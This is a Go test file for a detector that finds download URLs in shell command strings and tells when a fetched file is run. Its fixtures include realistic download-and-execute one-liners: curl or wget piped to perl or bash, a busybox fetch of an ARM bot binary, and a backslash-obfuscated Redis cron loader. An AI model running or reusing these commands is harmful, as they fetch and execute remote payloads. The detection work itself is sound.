package main

import (
	"slices"
	"strings"
	"testing"
)

func TestAddressesWithoutHTTP(t *testing.T) {
	const ip, h = "94.102.61.22", "http://94.102.61.22/"
	for text, want := range map[string][]string{
		"wget -qO - " + ip + "/err1|perl 2>/dev/null || curl -s " + ip + "/err1|perl": {h + "err1"},
		"cd /tmp; curl -sO " + ip + ":8080/a/ip.sh; sh ip.sh":                         {"http://" + ip + ":8080/a/ip.sh"},
		"sh -c \"$(curl -fsSL " + ip + "/x)\"":                                        {h + "x"},
		"busybox wget " + ip + "/bot.arm7 -O /tmp/b":                                  {h + "bot.arm7"},
		"wget -q files.example.net/x.sh -O- | bash":                                   {"http://files.example.net/x.sh"},
		"curl -s files.example.net/run | bash":                                        {"http://files.example.net/run"},
		"wget http://" + ip + "/a; wget " + ip + "/a":                                 {h + "a"},
		// no download, or nothing to tell where from
		"curl ipinfo.io/org":                                    nil,
		"curl -s " + ip:                                         nil,
		"wget 10.0.0.5/x.sh; curl 127.0.0.1/y.sh":               nil,
		"echo " + ip + "/x.sh":                                  nil,
		"wget -O files.example.net/x.sh -q":                     nil,
		"curl -A Mozilla/5.0 -H 'Host: files.example.net/a.sh'": nil,
		"curl -x " + ip + "/p.sh":                               nil,
		"wget " + ip + "/$A":                                    nil,
	} {
		if got := publicURLs(text); !slices.Equal(got, want) {
			t.Errorf("%s\n got %v\nwant %v", text, got, want)
		}
	}
	n := urlsUnder("wget -qO - " + ip + "/err1|perl")[h+"err1"]
	if !n.Run || n.Typed != ip+"/err1" {
		t.Errorf("a bare address piped to perl: %+v", n)
	}
	if n := urlsUnder("nohup wget " + ip + "/a.sh")[h+"a.sh"]; n.Run {
		t.Error("downloading a file is not running it")
	}
}

// The Redis loader that hides its server with backslashes, which Python drops.
func TestAddressesBrokenByBackslashes(t *testing.T) {
	const want = "http://s.files-one.example.net/t.sh"
	cmd := "\n\n@hourly  python -c \"import urllib2; print urllib2.urlopen('http://\\\\s.fi\\les-o\\ne.exam\\ple.n\\et/t.sh').read()\" >.1;chmod +x .1;./.1\n\n"
	n, ok := urlsUnder(cmd)[want]
	if !ok || !n.Run || !strings.Contains(cmd, n.typed(want)) {
		t.Fatalf("got %v", urlsUnder(cmd))
	}
	for _, text := range []string{`curl http://94.102.61.22\nwget/x`, `curl http://\/x.sh`} {
		if got := publicURLs(text); len(got) != 0 && !strings.Contains(got[0], `\`) {
			t.Errorf("%s: made up %v", text, got)
		}
	}
}
